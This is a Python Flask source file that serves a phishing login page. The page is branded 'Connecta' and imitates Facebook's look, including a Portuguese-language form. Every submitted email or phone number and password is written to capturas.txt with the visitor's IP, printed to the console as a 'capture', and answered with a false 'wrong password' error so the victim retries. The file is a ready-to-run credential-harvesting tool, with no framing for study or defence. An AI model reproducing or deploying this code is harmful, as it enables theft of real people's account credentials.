from flask import Flask, request, render_template_string, send_from_directory
import datetime
import os

app = Flask(__name__)

# Criar pasta static se não existir
if not os.path.exists('static'):
    os.makedirs('static')

LOGIN_PAGE = """
<!DOCTYPE html>
<html lang="pt">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Connecta — Entrar</title>
  <style>
    * {
      box-sizing: border-box;
      margin: 0;
      padding: 0;
    }

    html, body {
      width: 100%;
      min-height: 100%;
    }

    body {
      min-height: 100vh;
      background: #fff;
      color: #111;
      font-family: Arial, Helvetica, sans-serif;
      display: flex;
      justify-content: center;
      align-items: center;
      padding: 30px 20px;
    }

    .page {
      width: 100%;
      max-width: 600px;
    }

    .logo-area {
      text-align: center;
      margin-bottom: 55px;
    }

    .logo {
      display: block;
      width: 190px;
      max-width: 70%;
      height: auto;
      max-height: 100px;
      object-fit: contain;
      object-position: center;
      margin: 0 auto 12px;
    }

    .subtitle {
      color: #777;
      font-size: 16px;
    }

    .field {
      position: relative;
      margin-bottom: 18px;
    }

    .input {
      width: 100%;
      height: 86px;
      border: 2px solid #dfe3e8;
      border-radius: 28px;
      background: #fff;
      color: #111;
      padding: 0 65px 0 27px;
      font-size: 23px;
      outline: none;
      transition: border-color .2s, box-shadow .2s;
    }

    .input::placeholder {
      color: #69717d;
      opacity: 1;
    }

    .input:focus {
      border-color: #1877f2;
      box-shadow: 0 0 0 4px rgba(24, 119, 242, .10);
    }

    .password-toggle {
      position: absolute;
      right: 24px;
      top: 50%;
      transform: translateY(-50%);
      width: 38px;
      height: 38px;
      border: none;
      background: transparent;
      color: #68717d;
      font-size: 21px;
      cursor: pointer;
    }

    .login-button {
      width: 100%;
      height: 86px;
      border: none;
      border-radius: 43px;
      background: #1877f2;
      color: #fff;
      font-size: 27px;
      font-weight: 700;
      cursor: pointer;
      margin-top: 3px;
      transition: background .2s, transform .1s;
    }

    .login-button:hover {
      background: #166fe5;
    }

    .login-button:active {
      transform: scale(.985);
    }

    .forgot {
      display: block;
      text-align: center;
      margin-top: 30px;
      color: #1877f2;
      font-size: 21px;
      font-weight: 500;
      text-decoration: none;
      cursor: pointer;
    }

    .forgot:hover {
      text-decoration: underline;
    }

    .divider {
      display: flex;
      align-items: center;
      gap: 18px;
      margin: 42px 0;
    }

    .line {
      flex: 1;
      height: 1px;
      background: #ddd;
    }

    .divider-text {
      color: #777;
      font-size: 17px;
    }

    .create-button {
      width: 100%;
      height: 76px;
      border: 2px solid #1877f2;
      border-radius: 38px;
      background: #fff;
      color: #1877f2;
      font-size: 23px;
      font-weight: 700;
      cursor: pointer;
      transition: background .2s, transform .1s;
    }

    .create-button:hover {
      background: #f2f7ff;
    }

    .create-button:active {
      transform: scale(.985);
    }

    /* Mensagem de erro - só aparece após tentativa */
    .error-message {
      display: {{ error_display }};
      margin-bottom: 20px;
      padding: 16px 20px;
      border-radius: 16px;
      background: #fff2f2;
      border: 2px solid #fa3e3e;
      color: #fa3e3e;
      text-align: center;
      font-size: 16px;
      font-weight: 500;
    }

    .footer {
      text-align: center;
      margin-top: 35px;
      color: #999;
      font-size: 12px;
    }

    @media (max-width: 600px) {
      body {
        align-items: flex-start;
        padding: 38px 18px 25px;
      }

      .logo-area {
        margin-bottom: 42px;
      }

      .logo {
        width: 175px;
        max-width: 65%;
      }

      .subtitle {
        font-size: 14px;
      }

      .input {
        height: 72px;
        border-radius: 23px;
        padding-left: 20px;
        padding-right: 55px;
        font-size: 18px;
      }

      .password-toggle {
        right: 17px;
      }

      .login-button {
        height: 70px;
        border-radius: 35px;
        font-size: 22px;
      }

      .forgot {
        margin-top: 25px;
        font-size: 18px;
      }

      .divider {
        margin: 34px 0;
      }

      .create-button {
        height: 64px;
        border-radius: 32px;
        font-size: 19px;
      }
    }

    @media (max-width: 360px) {
      body {
        padding-left: 14px;
        padding-right: 14px;
      }

      .logo {
        width: 150px;
      }

      .input {
        font-size: 16px;
      }

      .login-button {
        font-size: 20px;
      }

      .create-button {
        font-size: 17px;
      }
    }
  </style>
</head>

<body>
  <main class="page">
    <section class="logo-area">
      <img src="/static/download.png" alt="Connecta" class="logo">
      <p class="subtitle">Entra para continuar</p>
    </section>

    <!-- Mensagem de erro -->
    <div class="error-message">
      Palavra-passe ou número de telefone errado, por favor tente novamente.
    </div>

    <form action="/login" method="POST" autocomplete="off">
      <div class="field">
        <input 
          name="email"
          class="input" 
          type="text" 
          placeholder="Número do celular ou email" 
          value="{{ email_value }}"
          autocomplete="off" 
          required
        >
      </div>

      <div class="field">
        <input 
          name="pass"
          id="password"
          class="input" 
          type="password" 
          placeholder="Senha" 
          autocomplete="off" 
          required
        >
        <button type="button" class="password-toggle" id="passwordToggle" aria-label="Mostrar senha">
          👁
        </button>
      </div>

      <button type="submit" class="login-button">Entrar</button>
    </form>

    <a href="#" class="forgot">Esqueceu a senha?</a>

    <div class="divider">
      <div class="line"></div>
      <span class="divider-text">ou</span>
      <div class="line"></div>
    </div>

    <button type="button" class="create-button">Criar nova conta</button>

    <footer class="footer">
      Connecta © 2024
    </footer>
  </main>

  <script>
    const password = document.getElementById("password");
    const passwordToggle = document.getElementById("passwordToggle");

    passwordToggle.addEventListener("click", function() {
      if (password.type === "password") {
        password.type = "text";
        passwordToggle.textContent = "🙈";
      } else {
        password.type = "password";
        passwordToggle.textContent = ".";
      }
    });
  </script>
</body>
</html>
"""

@app.route('/static/<path:filename>')
def static_files(filename):
    return send_from_directory('static', filename)

@app.route('/')
def index():
    return render_template_string(LOGIN_PAGE, 
                                  error_display="none",
                                  email_value="")

@app.route('/login', methods=['POST'])
def login():
    email = request.form.get('email', '')
    password = request.form.get('pass', '')
    
    # Capturar dados
    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    ip = request.remote_addr
    
    log_entry = f"""
[{timestamp}]
IP: {ip}
Email/Telefone: {email}
Senha: {password}
{'='*50}
"""
    
    # Salvar no arquivo
    with open('capturas.txt', 'a', encoding='utf-8') as f:
        f.write(log_entry)
    
    print(f"\n🎯 NOVA CAPTURA!")
    print(f"📧 Usuário: {email}")
    print(f"🔑 Senha: {password}")
    print(f"🌐 IP: {ip}")
    print("="*50)
    
    # Retorna mostrando erro (como Facebook faz)
    return render_template_string(LOGIN_PAGE,
                                  error_display="block",
                                  email_value=email)

if __name__ == '__main__':
    print("🚀 Servidor iniciado!")
    print("📱 Acesse: http://localhost:5000")
    print("💾 Dados salvos em: capturas.txt")
    print("="*50)
    
    app.run(host='0.0.0.0', port=5000, debug=False)
